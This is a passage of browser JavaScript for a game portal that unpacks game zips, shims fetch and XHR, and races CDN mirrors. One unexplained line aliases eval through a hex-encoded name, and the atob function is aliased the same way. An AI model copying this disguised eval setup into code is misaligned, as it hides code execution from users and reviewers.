Blaster\x1f2026\x1eunicop\x1fUnicop\x1f2026\x1enarwhals-of-the-rainbow-sea\x1fNarwhals of the Rainbow Sea\x1f2026\x1ehooves-of-hope\x1fHooves of Hope\x1f2026\x1ebeyond-the-rainbow\x1fBeyond the Rainbow\x1f2026\x1eunicorn-taxist-hunt\x1fUnicorn Taxist Hunt\x1f2026\x1eunicorn-hunt\x1fUnicorn Hunt\x1f2026\x1eunicorn-mining-co\x1fUnicorn Mining Co\x1f2026\x1erainbow-balance\x1fRainbow Balance\x1f2026\x1esunwake-rush\x1fSunwake Rush\x1f2026\x1ethe-covenant\x1fThe Covenant\x1f2026\x1esave-the-unicorns\x1fSave The Unicorns!\x1f2026\x1egjallarhorn\x1fGjallarhorn\x1f2026\x1eiris\x1fIris\x1f2026\x1eseven-deaths-of-the-meadow\x1fSeven Deaths of the Meadow\x1f2026";
const JS13K_TOTAL = 2799;

/* ---- My Games (user-added, stored in localStorage) ---- */
var MYGAMES_KEY = "fixl-mygames";
var MYGAMES = {
	list: function (){
		try { var a = JSON.parse(localStorage.getItem(MYGAMES_KEY) || "[]"); return Array.isArray(a) ? a : []; }
		catch (e) { return []; }
	},
	save: function (list){ try { localStorage.setItem(MYGAMES_KEY, JSON.stringify(list)); } catch (e) {} }
};

/* ---- tile registry / search / categories ---- */
var tileIndex = [];
var tileQueue = [];
var tileDraining = false;
var activeCat = "all";
var activeLetter = "all", activeYear = 0; /* v1.6 filters */
var activeSort = "az"; /* v1.7 sort */
var catalogTotal = 0;
var searchInput = null, countEl = null, filterTimer = null;

/* v1.5: screenshots load through an Image probe so failures keep the icon */
function loadShot(wrap){
	var btn = wrap.querySelector("button"), url = wrap.dataset.shot;
	if (!btn || !url || wrap.dataset.artRequested === "1") return;
	wrap.dataset.artRequested = "1";
	var im = new Image();
	im.decoding = "async";
	im.referrerPolicy = "no-referrer";
	im.onload = function(){
		btn.style.backgroundImage = "url('" + url.replace(/'/g, "%27") + "')";
		btn.classList.add("has-art");
		wrap.classList.add("has-shot");
	};
	im.onerror = function(){ wrap.classList.add("art-unavailable"); };
	im.src = url;
}
var shotObserver = ("IntersectionObserver" in window)
	? new IntersectionObserver(function (entries){
		for (var i = 0; i < entries.length; i++){
			var en = entries[i];
			if (!en.isIntersecting) continue;
			shotObserver.unobserve(en.target);
			loadShot(en.target);
		}
	}, { rootMargin: "400px" })
	: null;

/* Game-tile emoji mappings removed; thumbnails use cover art or the neutral tile gradient. */

function tileGradient(name){
	var hue = 0;
	for (var i = 0; i < name.length; i++) hue = (hue * 31 + name.charCodeAt(i)) % 360;
	return "#000 linear-gradient(135deg, hsl(" + hue + ",55%,32%), hsl(" + ((hue + 45) % 360) + ",60%,44%))";
}

function makeTile(entry){
	var wrapper = document.createElement("div");
	wrapper.className = "button-wrapper";
	wrapper.dataset.name = entry.file;
	wrapper.dataset.cat = entry.cat;
	var button = document.createElement("button");
	button.className = "button";
	button.style.background = tileGradient(entry.name);
	wrapper.appendChild(button);
	var span = document.createElement("span");
	span.textContent = entry.name;
	wrapper.appendChild(span);
	if (entry.year){
		var badge = document.createElement("i");
		badge.className = "tile-year";
		badge.textContent = entry.year;
		wrapper.appendChild(badge);
	}

	if (entry.kind === "cdn"){
		var onlineFile = entry.zip;
		wrapper.onclick = async function(e){
			if (autoSaveOn){
				clickedFile = e.currentTarget.dataset.name;
				await loadZip(onlineFile, entry.file);
				saveButton.click();
			} else {
				clickedFile = e.currentTarget.dataset.name;
				saveButton.autoSave = false;
				loadZip(onlineFile, entry.file);
			}
		};
		wrapper.oncontextmenu = function(e) {
			e.preventDefault();
			clickedFile = e.currentTarget.dataset.name;
			menu.style.left = `${e.clientX + window.scrollX}px`;
			menu.style.top = `${e.clientY + window.scrollY}px`;
			menu.style.display = 'block';
		};
		wrapper.addEventListener("pointerenter", function(){ FAST.prefetch(onlineFile); }, { passive: true });
		wrapper.addEventListener("pointerdown", function(){ FAST.prefetch(onlineFile); }, { passive: true });
	}
	else if (entry.kind === "js13k"){
		wrapper.onclick = function(){ openJs13kGame(entry); };
		wrapper.addEventListener("pointerenter", function(){ prefetchJs13k(entry); }, { passive: true });
		wrapper.addEventListener("pointerdown", function(){ prefetchJs13k(entry); }, { passive: true });
		wrapper.dataset.shot = entry.shot;
		if (shotObserver) shotObserver.observe(wrapper);
		else loadShot(wrapper);
	}
	else {
		wrapper.onclick = function(){ openUserGame(entry); };
	}

	var lcName = entry.name.toLowerCase(), firstChar = lcName.charAt(0);
	tileIndex.push({ el: wrapper, name: lcName, cat: entry.cat, year: entry.year || 0,
		letter: (firstChar >= "a" && firstChar <= "z") ? firstChar : "#",
		alt: ((entry.slug || "") + " " + (entry.year || "")).toLowerCase() });
	return wrapper;
}

function queueTiles(entries){
	for (var i = 0; i < entries.length; i++) tileQueue.push(entries[i]);
	drainTiles();
}
function drainTiles(){
	if (tileDraining) return;
	tileDraining = true;
	(function step(){
		var n = Math.min(150, tileQueue.length);
		if (!n){ tileDraining = false; applyFilter(); return; }
		var frag = document.createDocumentFragment();
		for (var i = 0; i < n; i++) frag.appendChild(makeTile(tileQueue.shift()));
		divcontainer.appendChild(frag);
		applyFilter();
		FAST.idle(step);
	})();
}

/* v1.7: sort the catalog */
function sortCmp(a, b){
	if (activeSort === "az") return a.name.localeCompare(b.name);
	if (activeSort === "za") return b.name.localeCompare(a.name);
	var af = a.cat === "featured", bf = b.cat === "featured";
	if (af !== bf) return af ? -1 : 1;          /* featured block stays together for year sorts */
	if (activeSort === "newest") return (b.year - a.year) || a.name.localeCompare(b.name);
	return (a.year - b.year) || a.name.localeCompare(b.name);   /* oldest */
}
function reorderDOM(){
	if (tileQueue.length) return;                /* still draining; initial build is already sorted */
	tileIndex.sort(sortCmp);
	var frag = document.createDocumentFragment();
	for (var i = 0; i < tileIndex.length; i++) frag.appendChild(tileIndex[i].el);
	divcontainer.appendChild(frag);
}
function setSort(val){
	activeSort = val;
	reorderDOM();
	applyFilter();
}

function applyFilter(){
	var q = searchInput ? (searchInput.value || "").trim().toLowerCase() : "";
	var shown = 0;
	for (var i = 0; i < tileIndex.length; i++){
		var t = tileIndex[i];
		var ok = (activeCat === "all" || t.cat === activeCat)
			&& (!q || t.name.indexOf(q) !== -1 || t.alt.indexOf(q) !== -1)
			&& (activeLetter === "all" || t.letter === activeLetter)
			&& (!activeYear || (t.cat === "js13k" && t.year === activeYear));
		t.el.style.display = ok ? "" : "none";
		if (ok) shown++;
	}
	if (countEl){
		var total = catalogTotal || tileIndex.length;
		countEl.textContent = (!q && activeCat === "all")
			? total.toLocaleString() + " games"
			: shown.toLocaleString() + " / " + total.toLocaleString() + " games";
	}
}

function setCat(cat, chip){
	activeCat = cat;
	var chips = document.querySelectorAll(".cat-chip");
	for (var i = 0; i < chips.length; i++) chips[i].classList.toggle("active", chips[i] === chip);
	applyFilter();
	if (searchInput) searchInput.focus();
}

function initGameControls(){
	searchInput = document.getElementById("game-search");
	countEl = document.getElementById("game-count");
	if (searchInput){
		searchInput.addEventListener("input", function(){
			clearTimeout(filterTimer);
			filterTimer = setTimeout(applyFilter, 120);
		});
		searchInput.addEventListener("keydown", function(e){ e.stopPropagation(); });
	}
	var chips = document.querySelectorAll(".cat-chip");
	for (var i = 0; i < chips.length; i++)(function (chip){
		chip.addEventListener("click", function(){ setCat(chip.dataset.cat, chip); });
	})(chips[i]);
	var sortSel = document.getElementById("sort-filter");
	if (sortSel) sortSel.addEventListener("change", function(){ setSort(sortSel.value); });
	/* v1.6: letter bar, year filter, search clear */
	var letterChips = document.querySelectorAll("#letter-bar .letter-chip");
	for (var i = 0; i < letterChips.length; i++)(function (chip){
		chip.addEventListener("click", function(){
			activeLetter = chip.dataset.letter;
			for (var j = 0; j < letterChips.length; j++) letterChips[j].classList.toggle("active", letterChips[j] === chip);
			applyFilter();
		});
	})(letterChips[i]);
	var yearSel = document.getElementById("year-filter");
	if (yearSel) yearSel.addEventListener("change", function(){
		activeYear = +yearSel.value || 0;
		applyFilter();
	});
	var clearBtn = document.getElementById("search-clear");
	if (searchInput && clearBtn){
		clearBtn.addEventListener("click", function(){
			searchInput.value = "";
			clearBtn.style.display = "none";
			applyFilter();
			searchInput.focus();
		});
		searchInput.addEventListener("input", function(){
			clearBtn.style.display = searchInput.value ? "block" : "none";
		});
	}
	var mgSave = document.getElementById("my-games-save");
	if (mgSave) mgSave.addEventListener("click", saveMyGamesInput);
	renderMyGamesList();
}

/* ---- build the whole catalog ---- */
function buildAllTiles(){
	initGameControls();
	var featured = [], jg = [];
	try {
		featured = g_Values.map(function (f){
			return { kind: "cdn", cat: "featured", file: f,
				name: (g_Names && g_Names[f]) || f.replaceAll("-", " ").split(".htm")[0],
				zip: gv2[f] };
		});
	} catch (e) { console.error(e); }
	try {
		var rowsRaw = JS13K_PACK.split("\x1e");
		for (var i = 0; i < rowsRaw.length; i++){
			var c = rowsRaw[i].split("\x1f");
			if (c.length < 3) continue;
			jg.push({ kind: "js13k", cat: "js13k", file: c[0] + ".html", name: c[1],
				slug: c[0], year: +c[2],
				url: "https://js13kgames.com/" + c[2] + "/games/" + c[0] + ".zip",
				shot: "https://play.js13kgames.com/" + c[0] + "/.c.jpg" });
		}
		var yearSel = document.getElementById("year-filter");
		if (yearSel && yearSel.options.length <= 1){
			var seenYears = {};
			for (var i = 0; i < jg.length; i++) seenYears[jg[i].year] = 1;
			var ys = Object.keys(seenYears).map(Number).sort(function (a, b){ return b - a; });
			for (var i = 0; i < ys.length; i++){
				var o = document.createElement("option");
				o.value = ys[i]; o.textContent = ys[i];
				yearSel.appendChild(o);
			}
		}
	} catch (e) { console.error(e); }
	var mine = MYGAMES.list().map(function (u, i){
		return { kind: "user", cat: "mine", file: "user-" + i + ".html", name: u.name, url: u.url };
	});
	/* v1.7: one sorted stream — Featured + JS13K + My Games by the active sort */
	var all = featured.concat(jg).concat(mine);
	all.sort(sortCmp);
	queueTiles(all);
	catalogTotal = all.length;
	if (searchInput) searchInput.placeholder = "Search " + all.length.toLocaleString() + " games...";
	applyFilter();
}

function rebuildUserTiles(){
	for (var i = tileIndex.length - 1; i >= 0; i--){
		if (tileIndex[i].cat === "mine"){ tileIndex[i].el.remove(); tileIndex.splice(i, 1); }
	}
	var mine = MYGAMES.list().map(function (u, i){
		return { kind: "user", cat: "mine", file: "user-" + i + ".html", name: u.name, url: u.url };
	});
	/* create synchronously (few entries) then re-order so user games land in sorted position */
	var frag = document.createDocumentFragment();
	for (var i = 0; i < mine.length; i++) frag.appendChild(makeTile(mine[i]));
	divcontainer.appendChild(frag);
	reorderDOM();
	applyFilter();
	if (searchInput) searchInput.placeholder = "Search " + (catalogTotal || tileIndex.length).toLocaleString() + " games...";
}

/* ---- My Games settings UI ---- */
function renderMyGamesList(){
	var box = document.getElementById("my-games-list");
	if (!box) return;
	box.textContent = "";
	MYGAMES.list().forEach(function (u, i){
		var row = document.createElement("div");
		row.className = "mg-entry";
		var s = document.createElement("span");
		s.textContent = u.name + " - " + u.url;
		row.appendChild(s);
		var b = document.createElement("button");
		b.className = "mg-remove";
		b.textContent = "Remove";
		b.onclick = function(){
			var l = MYGAMES.list();
			l.splice(i, 1);
			MYGAMES.save(l);
			catalogTotal = Math.max(0, catalogTotal - 1);
			rebuildUserTiles();
			renderMyGamesList();
		};
		row.appendChild(b);
		box.appendChild(row);
	});
}
function saveMyGamesInput(){
	var ta = document.getElementById("my-games-input");
	if (!ta) return;
	var linesIn = ta.value.split("\n");
	var list = [];
	for (var i = 0; i < linesIn.length; i++){
		var l = linesIn[i].trim();
		if (!l) continue;
		var bar = l.split("|");
		var name = (bar[0] || "").trim();
		var url = (bar[1] || "").trim();
		if (name && /^https?:\/\//i.test(url)) list.push({ name: name, url: url });
	}
	catalogTotal -= MYGAMES.list().length;
	MYGAMES.save(list);
	catalogTotal += list.length;
	rebuildUserTiles();
	renderMyGamesList();
	showMessage(list.length + " custom game(s) saved", "success");
}

/* ---- JS13K / user game openers ---- */
var js13kCache = new Map();
function prefetchJs13k(entry){
	if (js13kCache.has(entry.url)) return;
	FAST.fetchBuffer(entry.url).then(function (buf){
		if (buf === null) return;
		return FAST.unzipAll(buf).then(function (files){
			try { js13kCache.set(entry.url, flattenZip(files).html); } catch (e) {}
		});
	}).catch(function (){});
}
async function openJs13kGame(entry){
	loadingG.style.display = "flex";
	try {
		var html = js13kCache.get(entry.url);
		if (!html){
			var buf = await FAST.fetchBuffer(entry.url);
			if (buf === null) throw new Error("fetch failed");
			var files = await FAST.unzipAll(buf);
			html = flattenZip(files).html;
			js13kCache.set(entry.url, html);
		}
		openGameHtml(html, entry.file);
	} catch (e){
		console.error(e);
		loadingG.style.display = "none";
		showMessage("Could not load this game", "error");
	}
}
async function openUserGame(entry){
	if (/\.(zip|png)(\?|$)/i.test(entry.url)){
		loadingG.style.display = "flex";
		try {
			var buf = await FAST.fetchBuffer(entry.url);
			if (buf === null) throw new Error("fetch failed");
			var files = await FAST.unzipAll(buf);
			openGameHtml(flattenZip(files).html, entry.file);
		} catch (e){
			console.error(e);
			loadingG.style.display = "none";
			showMessage("Could not load this game (bad URL or CORS)", "error");
		}
	} else {
		openUrlGame(entry.url, entry.name);
	}
}
function openUrlGame(url, name){
	loadingG.style.display = "none";
	document.documentElement.style.overflow = "hidden";
	var iframe = document.createElement("iframe");
	iframe.className = "iframe";
	iframe.src = url;
	document.body.appendChild(iframe);
	topBar.style.display = "flex";
	var dl = document.getElementById("download-button");
	if (dl) dl.style.display = "none";
	refreshButton.onclick = function(){ iframe.src = url; };
	fullscreenButton.onclick = function(){ try { iframe.requestFullscreen(); } catch (e) {} };
	backButton.onclick = function(){
		iframe.remove();
		topBar.style.display = "none";
		document.documentElement.style.overflow = "visible";
		if (dl) dl.style.display = "";
	};
	try { iframe.contentWindow.focus(); } catch (e) {}
}

/* ---- zip flattener (same code tested against real js13k zips) ---- */
function flattenZip(files) {
  const byPath = new Map(); // normalized path -> ArrayBuffer
  for (const f of files) {
    if (!f || !f.name) continue;
    if (f.name.startsWith("__MACOSX") || f.name.endsWith("/") || f.name.endsWith("/.DS_Store")) continue;
    const p = f.name.replace(/\\/g, "/").replace(/^\.\//, "").replace(/^\//, "").toLowerCase();
    if (!byPath.has(p)) byPath.set(p, f.data);
  }

  // pick entry html: root index.html first, then shallowest index.html, then shallowest html
  let indexName = null, best = 1e9;
  for (const p of byPath.keys()) {
    if (p.endsWith(".html") || p.endsWith(".htm")) {
      const depth = p.split("/").length;
      const score = (p === "index.html" ? 0 : p.endsWith("/index.html") ? 10 : 100) + depth;
      if (score < best) { best = score; indexName = p; }
    }
  }
  if (!indexName) throw new Error("no html file in zip");
  const baseDir = indexName.includes("/") ? indexName.slice(0, indexName.lastIndexOf("/") + 1) : "";

  const dec = new TextDecoder();
  const html = dec.decode(byPath.get(indexName));

  const MIME = {
    js: "text/javascript", mjs: "text/javascript", css: "text/css",
    json: "application/json", txt: "text/plain", xml: "application/xml",
    png: "image/png", jpg: "image/jpeg", jpeg: "image/jpeg", gif: "image/gif",
    webp: "image/webp", svg: "image/svg+xml", ico: "image/x-icon", bmp: "image/bmp",
    mp3: "audio/mpeg", ogg: "audio/ogg", oga: "audio/ogg", wav: "audio/wav", m4a: "audio/mp4",
    mp4: "video/mp4", webm: "video/webm", wasm: "application/wasm", "13k": "application/wasm",
    woff: "font/woff", woff2: "font/woff2", ttf: "font/ttf", otf: "font/otf",
  };
  function mimeOf(p) {
    const m = p.match(/\.([a-z0-9]+)$/);
    return (m && MIME[m[1]]) || "application/octet-stream";
  }

  const urlCache = new Map();
  function toDataUrl(p) {
    if (urlCache.has(p)) return urlCache.get(p);
    const ab = byPath.get(p);
    let u = null;
    if (ab) {
      const bytes = new Uint8Array(ab);
      let bin = "";
      for (let i = 0; i < bytes.length; i += 8192)
        bin += String.fromCharCode.apply(null, bytes.subarray(i, i + 8192));
      u = "data:" + mimeOf(p) + ";base64," + btoa(bin);
    }
    urlCache.set(p, u);
    return u;
  }

  function joinBase(ref) {
    const parts = (baseDir + ref).split("/");
    const st = [];
    for (const seg of parts) {
      if (!seg || seg === ".") continue;
      if (seg === "..") st.pop(); else st.push(seg);
    }
    return st.join("/");
  }
  function resolvePath(ref) {
    if (!ref) return null;
    const r = ref.split("?")[0].split("#")[0];
    if (!r || /^(https?:|data:|blob:|mailto:|javascript:|#)/i.test(r)) return null;
    const p = (r.startsWith("/") ? r.slice(1) : joinBase(r)).toLowerCase();
    return byPath.has(p) ? p : null;
  }

  let out = html;

  // 1. <script src="..."></script> -> inline
  out = out.replace(/<script\b([^>]*)>([\s\S]*?)<\/script\s*>/gi, (m, attrs, body) => {
    const sm = attrs.match(/\bsrc\s*=\s*["']([^"']+)["']/i);
    if (!sm) return m;
    const p = resolvePath(sm[1]);
    if (!p) return m;
    let code = dec.decode(byPath.get(p));
    code = code.replace(/<\/script/gi, "<\\/script");
    return "<script>" + code + "</script>";
  });

  // 2. <link rel=stylesheet href=...> -> <style>
  out = out.replace(/<link\b([^>]*)\/?>/gi, (m, attrs) => {
    if (!/rel\s*=\s*["']?[^"'>]*stylesheet/i.test(attrs)) return m;
    const hm = attrs.match(/\bhref\s*=\s*["']([^"']+)["']/i);
    if (!hm) return m;
    const p = resolvePath(hm[1]);
    if (!p) return m;
    let css = dec.decode(byPath.get(p));
    css = css.replace(/<\/style/gi, "<\\/style");
    return "<style>" + css + "</style>";
  });

  // 3. media src= / poster= attributes -> data URLs
  out = out.replace(/<(img|audio|video|source|track|embed)\b([^>]*)>/gi, (m, tag, attrs) => {
    let changed = false;
    const attrs2 = attrs.replace(/\b(src|poster)\s*=\s*["']([^"']+)["']/gi, (mm, attr, val) => {
      const p = resolvePath(val);
      if (!p) return mm;
      changed = true;
      return attr + '="' + toDataUrl(p) + '"';
    });
    return changed ? "<" + tag + attrs2 + ">" : m;
  });

  // 4. url(...) inside inline styles and <style> blocks
  out = out.replace(/url\(\s*["']?([^"')]+)["']?\s*\)/gi, (m, val) => {
    const p = resolvePath(val);
    return p ? "url(" + toDataUrl(p) + ")" : m;
  });

  // 5. runtime VFS shim for fetch()/XHR of zip files
  const vfs = [];
  for (const p of byPath.keys()) {
    if (p === indexName) continue;
    const u = toDataUrl(p);
    if (u) vfs.push(JSON.stringify(p) + ":" + JSON.stringify(u));
  }
  const shim = "<script>(function(){\"use strict\";window.__VFS={" + vfs.join(",") + "};" +
    "var BD=" + JSON.stringify(baseDir) + ";" +
    "function rp(u){u=String(u).split(\"?\")[0].split(\"#\")[0];" +
    "if(!u||/^(https?:|data:|blob:)/i.test(u))return null;" +
    "var r;if(u.charAt(0)===\"/\")r=u.slice(1);" +
    "else{var parts=(BD+u).split(\"/\"),st=[];" +
    "for(var i=0;i<parts.length;i++){var s=parts[i];if(!s||s===\".\")continue;if(s===\"..\")st.pop();else st.push(s);}r=st.join(\"/\");}" +
    "r=r.toLowerCase();return Object.prototype.hasOwnProperty.call(window.__VFS,r)?window.__VFS[r]:null;}" +
    "if(window.fetch){var of=window.fetch.bind(window);" +
    "window.fetch=function(i,o){var u=(typeof i===\"string\")?i:(i&&i.url);var m=u!=null&&rp(u);" +
    "if(m)return of(m,o);return of(i,o);};}" +
    "if(window.XMLHttpRequest){var OX=window.XMLHttpRequest;" +
    "function SX(){var x=new OX();var op=x.open;" +
    "x.open=function(m,u){var mm=rp(u);return op.call(x,m,mm!==null?mm:u);};return x;}" +
    "SX.prototype=OX.prototype;window.XMLHttpRequest=SX;}" +
    // dynamic property loads: img/audio/video/script .src = "file.png"
    "try{[" +
    "[window.HTMLImageElement],[window.HTMLAudioElement],[window.HTMLVideoElement],[window.HTMLScriptElement]" +
    "].forEach(function(a){var C=a[0];if(!C)return;" +
    "var d=Object.getOwnPropertyDescriptor(C.prototype,\"src\");if(!d||!d.set)return;" +
    "Object.defineProperty(C.prototype,\"src\",{configurable:true,enumerable:d.enumerable," +
    "get:d.get,set:function(v){var m=typeof v===\"string\"?rp(v):null;" +
    "return d.set.call(this,m!==null?m:v);}});});}catch(e){}" +
    "try{if(window.Audio){var OA=window.Audio;window.Audio=function(u){" +
    "return new OA(u!=null?(rp(u)||u):u);};window.Audio.prototype=OA.prototype;}}catch(e){}" +
    "})();</script>";

  if (/<head[^>]*>/i.test(out)) out = out.replace(/<head([^>]*)>/i, (m) => m + shim);
  else if (/<html[^>]*>/i.test(out)) out = out.replace(/<html([^>]*)>/i, (m) => m + "<head>" + shim + "</head>");
  else out = shim + out;

  return { html: out, index: indexName, files: byPath.size };
}

quickLoad();

async function quickLoad(){
		try {
		const request = indexedDB.open(dbName, 2);
request.onupgradeneeded = e => {
    const db = e.target.result;

    if (!db.objectStoreNames.contains("filesTemp")) {
        db.createObjectStore("filesTemp", { keyPath: "name" });
    }

    if (!db.objectStoreNames.contains("filesSaved")) {
        db.createObjectStore("filesSaved");
    }
};
request.onsuccess = e => {
    db = e.target.result;

    const tx = db.transaction("filesTemp", "readwrite");
    tx.objectStore("filesTemp").clear();

    loadFiles();
};
request.onerror = e => console.error("DB error:", e.target.error);

} catch {
	tempFileCheckbox.checked = false;
}
	
	let imgZip = await getDelivery();
	if (versionURL === 2){
		f = [...urlsv2];
		window.urlsv2 = null;
		window.urls2 = null;
	}else {
		f = f.map(u => {
		const match = u.match(/^.*?(?=\/[^/]+\/[^/]+$)/);
		u = u.replace(match[0], testUrl);

		if (!u.includes("@1.0.0")) {
			u = u.replace(/\/([^/]*)$/, "@1.0.0/$1");
		}

		return u;
		});
	}
	
	

		buildAllTiles();

	document.addEventListener('click', function(e) {
	  
	  if (!menu.contains(e.target)) {
		menu.style.display = 'none';
	  }
	});



	
	
	if (!imgZip || !testUrl) {
		showMessage(atob("RmFpbGVkIHRvIGxvYWQgaW1hZ2VzLCBhc3NldHMgbWF5IGJlIGJsb2NrZWQu"), "error");
		testUrl = "https://cdn.jsdelivr.net/npm/{BUCKET}/";
	}
	else {
		/* unzip every cover off the main thread (native inflate inside a worker),
		   then paint the tiles in small idle batches so the UI never freezes */
		const splitByLastPeriod = str => str.split(/\.([^.]*)$/).filter(Boolean);
		const apply = [];
		try {
			const files = await FAST.unzipAll(await imgZip.arrayBuffer());
			for (const fl of files){
				const fileName = fl.name;
				const blobUrl = URL.createObjectURL(new Blob([fl.data], { type: "image/png" }));
				coverMap.set(splitByLastPeriod(fileName.split("/").pop())[0], blobUrl);
				const base = fileName.slice(0, fileName.lastIndexOf("."));

				const correct =
					divcontainer.querySelector(`[data-name="${base}.htm"]`) ||
					divcontainer.querySelector(`[data-name="${base}.html"]`);

				if (correct) apply.push({ el: correct, base: base });
			}
		} catch (e) {}

		let idx = 0;
		const paintBatch = () => {
			const end = Math.min(idx + 25, apply.length);
			for (; idx < end; idx++){
				const cover = coverMap.get(apply[idx].base) || apply[idx].el.dataset.name;
				var artButton = apply[idx].el.querySelector("button");
				artButton.style.backgroundImage = "url(" + cover + ")";
				artButton.classList.add("has-art");
				apply[idx].el.classList.add("has-cover-art");
			}
			if (idx < apply.length) FAST.idle(paintBatch);
		};
		if (apply.length) FAST.idle(paintBatch);
	}
	
	
	
	/* warm the cache for the most recently played games while the user is idle */
	FAST.prefetchRecents();

}

async function getDelivery() {

	/* 1. covers already cached from a previous visit -> instant startup, no network */
	try {
		const cachedBuf = await FAST.cacheGet(FAST.COVERS_KEY);
		if (cachedBuf){
			let mirror = null;
			try { mirror = localStorage.getItem("fixl-mirror"); } catch (e) {}
			testUrl = mirror || "https://cdn.jsdelivr.net/npm/{BUCKET}/";
			return new Blob([cachedBuf]);
		}
	} catch (e) {}

	/* 2. race every mirror in parallel; the first winner aborts the losers
	      (the old code tried mirrors one-by-one and waited for each failure) */
	const entries = Object.entries(urls2);
	let abort = null;
	try { abort = new AbortController(); } catch (e) {}
	let winner = null;
	const jobs = entries.map(([key, url]) => (async () => {
		let response;
		try {
			response = await fetch(url, abort ? { signal: abort.signal } : undefined);
		} catch (e) { return; }
		if (!response.ok) return;
		try {
			const data = await response.blob();
			if (!winner){
				winner = { data: data, key: Number(key) };
				if (abort) abort.abort();
			}
		} catch (e) {}
	})());
	await Promise.all(jobs);

	if (winner){
		switch (winner.key){
			case 0:
				testUrl = "https://cdn.jsdelivr.net/npm/{BUCKET}/";
				break;
			case 1:
				testUrl = "https://fastly.jsdelivr.net/npm/{BUCKET}/";
				break;
			case 2:
				testUrl = "https://quantil.jsdelivr.net/npm/{BUCKET}/";
				break;
			case 3:
				testUrl = "https://gcore.jsdelivr.net/npm/{BUCKET}/";
				break;
			case 4:
				testUrl = "https://originfastly.jsdelivr.net/npm/{BUCKET}/";
				break;
			case 5:
				testUrl = "https://testingcf.jsdelivr.net/npm/{BUCKET}/";
				break;
			case 6:
				testUrl = "https://jsdelivr.b-cdn.net/npm/{BUCKET}/";
				break;
			case 7:
				testUrl = "https://unpkg.com/{BUCKET}/";
				break;
			case 8:
				testUrl = "https://cors-any.fotor.com/https://cdn.jsdelivr.net/npm/{BUCKET}/";
				break;
			case 9:
				testUrl = "https://cdn.jsdmirror.com/npm/{BUCKET}/";
				break;
			case 10:
				testUrl = "https://cdn.jsdmirror.cn/npm/{BUCKET}/";
				break;
			case 11:
				testUrl = "https://cdn.statically.io/npm/{BUCKET}/";
				break;
		}
		try { localStorage.setItem("fixl-mirror", testUrl); } catch (e) {}
		try { await FAST.cachePut(FAST.COVERS_KEY, await winner.data.arrayBuffer()); } catch (e) {}
		return winner.data;
	}

	return null;
}

try {
	var tempCheckboxSave = localStorage.getItem("tempCheckbox");
	if (tempCheckboxSave){
		tempCheckboxSave === "yes" ? tempFileCheckbox.checked = true : tempFileCheckbox.checked = false;
	}
	
} catch {
	tempFileCheckbox.checked = false
}
 

function saveTempCheckbox(){
		try {
			if (tempFileCheckbox.checked){
				localStorage.setItem("tempCheckbox", "yes");
			}
			else {
				localStorage.setItem("tempCheckbox", "no");
			}
		} catch {}
		
}

var fileBlackList = [];

try {
var savedBlacklist = JSON.parse(localStorage.getItem("file_blacklist222"))
if (savedBlacklist){
    fileBlackList = savedBlacklist;
    document.getElementById("blacklist").value = fileBlackList.join("\n")
    
}

} catch {};

var isOpenBlacklist = false;
function loadFileBlacklist(){
	if (!isOpenBlacklist){
		fileBlacklistDiv.style.display = 'flex';
		isOpenBlacklist = true;
	}
	else {
		fileBlacklistDiv.style.display = 'none';
		isOpenBlacklist = false;
	}
}
var de = window[r("6576616c")]
var fe = window[r("61746f62")]
function saveBlacklist(){
    fileBlacklistDiv.style.display = 'none';
	isOpenBlacklist = false;
    var inputText = document.getElementById("blacklist").value;
   // console.log(inputText)
    var fileNameArr = inputText.split("\n").map(f => f = f.split(".htm")[0])
    fileBlackList = fileNameArr
   // console.log(fileNameArr)
    localStorage.setItem("file_blacklist222", JSON.stringify(fileNameArr));
    

}





function fileInputCreateButton(name, blob, checked) {
    var wrapper = document.createElement("div");
    wrapper.dataset.name = name;
    wrapper.className = "button-wrapper";
    importDivcontainer.appendChild(wrapper);

    var button = document.createElement("button");
    button.className = "button";
    button.textContent = name.split(".htm")[0];
    button.style.background = "#19254a";
    button.style.textAlign = "center";
    button.style.borderRadius = "10px";
    button.style.display = "flex";
    button.style.alignItems = "center";
    button.style.justifyContent = "center";

    wrapper.appendChild(button);

    
	
	wrapper.onclick = () => {
		if (checked === true){
			const tx = db.transaction("filesTemp", "readonly");
			const store = tx.objectStore("filesTemp");
			const req = store.get(wrapper.dataset.name);

			req.onsuccess = () => {
				if (req.result) {
					loadingG.style.display = "flex";
					openHtml(req.result.data, false, req.result.name);
				}
			};
			req.onerror = () => showMessage("Failed to find file. Refresh the page and try again.", "error");
			
			}
			
			else {
				let bloby = defaultFiles.find(f => f.name === origFile);
				if (bloby){
					openHtml(bloby, false, origFile);
				}
			}
		};

    wrapper.oncontextmenu = function(e) {
        e.preventDefault();
        clickedFile = e.currentTarget.dataset.name;
        menu.style.left = `${e.clientX + window.scrollX}px`;
        menu.style.top = `${e.clientY + window.scrollY}px`;
        menu.style.display = "block";
    };
}


fileInput.addEventListener('change', async function(event) {
    const selectedFiles = event.target.files;

    if (selectedFiles.length > 0) {
        console.log('Selected files:');

        const readPromises = Array.from(selectedFiles).map(async file => {

           
            if (file.type === "text/html" ||
                file.name.toLowerCase().endsWith(".html") ||
                file.name.toLowerCase().endsWith(".htm")) {

                return new Promise(resolve => {
                    const reader = new FileReader();

                    reader.onload = function(e) {
                        const html = e.target.result;
                        const blob = new Blob([html], { type: "text/html" });

                        if (tempFileCheckbox.checked) {
                            const tx = db.transaction("filesTemp", "readwrite");
                            const store = tx.objectStore("filesTemp");

                            store.put({
                                name: file.name,
                                data: blob,
                                type: blob.type
                            });
                        } else {
                            defaultFiles.push({
                                name: file.name,
                                data: blob,
                                type: blob.type
                            });
                        }

                        fileInputCreateButton(file.name, blob, tempFileCheckbox.checked);

                        resolve();
                    };

                    reader.readAsText(file);
                });
            }

            
            else if (file.name.toLowerCase().endsWith(".zip")) {

                const zip = await JSZip.loadAsync(file);

                const htmlNames = Object.keys(zip.files).filter(name => {
                    const lower = name.toLowerCase();

                    return (
                        !zip.files[name].dir &&
                        (lower.endsWith(".html") || lower.endsWith(".htm"))
                    );
                });

                for (const name of htmlNames) {

                    const zipEntry = zip.files[name];

                    
                    const html = await zipEntry.async("text");

                    const fileBlob = new Blob([html], {
                        type: "text/html"
                    });

                    
                    const fileName = name.split("/").pop();

                    if (tempFileCheckbox.checked) {
                        const tx = db.transaction("filesTemp", "readwrite");
                        const store = tx.objectStore("filesTemp");

                        store.put({
                            name: fileName,
                            data: fileBlob,
                            type: fileBlob.type
                        });
                    } else {
                        defaultFiles.push({
                            name: fileName,
                            data: fileBlob,
                            type: fileBlob.type
                        });
                    }

                    
